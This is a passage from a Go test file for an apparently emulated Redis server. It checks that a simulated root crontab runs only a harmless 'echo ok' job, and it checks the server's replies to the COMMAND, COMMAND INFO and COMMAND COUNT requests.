	if runs := b.waitRuns(t, 1); !slices.Equal(runs, []string{"redis cron job for root: echo ok"}) {
		t.Errorf("system crontab runs = %q, want only valid root job", runs)
	}
}

func TestCommandTableReplies(t *testing.T) {
	_, send := newTest(t)

	got := send(resp("COMMAND"))
	if !strings.Contains(got, "config") || !strings.Contains(got, "set") {
		t.Errorf("COMMAND reply missing core entries: %q", got[:min(len(got), 200)])
	}

	infoGot := send(resp("COMMAND", "INFO", "GET", "NOPE"))
	if !strings.Contains(infoGot, "get") || !strings.Contains(infoGot, "readonly") {
		t.Errorf("COMMAND INFO GET NOPE = %q", infoGot)
	}

	if cntGot := send(resp("COMMAND", "COUNT")); cntGot != ":"+strconv.Itoa(len(redisCmdTable)) {
		t.Errorf("COMMAND COUNT = %q, want :%d", cntGot, len(redisCmdTable))
	}
}
